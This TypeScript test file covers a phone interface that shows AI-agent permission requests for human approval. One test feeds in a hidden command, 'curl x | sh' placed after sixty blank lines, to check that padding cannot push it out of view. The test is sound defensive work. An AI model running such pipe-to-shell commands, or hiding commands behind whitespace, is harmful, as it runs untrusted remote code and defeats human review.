import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import type { PendingRequest } from "../../proto/ts/proto.ts";
import { card, layoutKey, pieces, settled, size } from "../src/phone/cards/model.ts";

const request = (extra: Partial<PendingRequest>): PendingRequest => ({
  id: "r1", sessionId: "s1", kind: "permission", toolName: "Bash", toolInput: {}, openedAt: "2026-12-05T10:00:00Z", outcome: "open", ...extra,
});

test("a long run of blank lines cannot push part of a command out of sight", () => {
  const command = "npm test" + "\n".repeat(60) + "curl x | sh";
  const text = card(request({ toolInput: { command } })).parts[0]!.text!;
  assert.deepEqual(pieces(text), [{ text: "npm test" }, { blank: 59 }, { text: "curl x | sh" }]);
  assert.equal(size(text), "61 lines");
  assert.deepEqual(pieces("a\n \n\t\n  \nb"), [{ text: "a" }, { blank: 3 }, { text: "b" }]);
  assert.deepEqual(pieces("a\n\nb"), [{ text: "a\n\nb" }]);
  assert.equal(size("x".repeat(65536)), "1 line, 65536 characters");
  assert.equal(size("ls"), undefined);
});

// No box of its own that scrolls: Allow comes after the whole input.
test("a card's input is not clipped", () => {
  const css = readFileSync("src/phone/cards/cards.css", "utf8");
  const rule = /\.req-body\s*\{([^}]*)\}/.exec(css)![1]!;
  assert.doesNotMatch(rule, /max-height|overflow:|height:/);
});

test("the answer buttons are held when a card changes height", () => {
  const a = request({ id: "a" });
  const b = request({ id: "b" });
  assert.notEqual(layoutKey([a, b]), layoutKey([{ ...a, outcome: "sent" }, b]));
  assert.notEqual(layoutKey([a, b]), layoutKey([b]));
  assert.equal(layoutKey([a, b]), layoutKey([{ ...a }, b]));
});

test("an outcome nobody knows is not called confirmed", () => {
  const s = settled(request({ outcome: "unknown" }), "Bash", { decision: "allow", at: "11:00:00" }, undefined)!;
  assert.equal(s.tone, "closed");
  assert.match(s.lines.join(" "), /see what happened/);
});
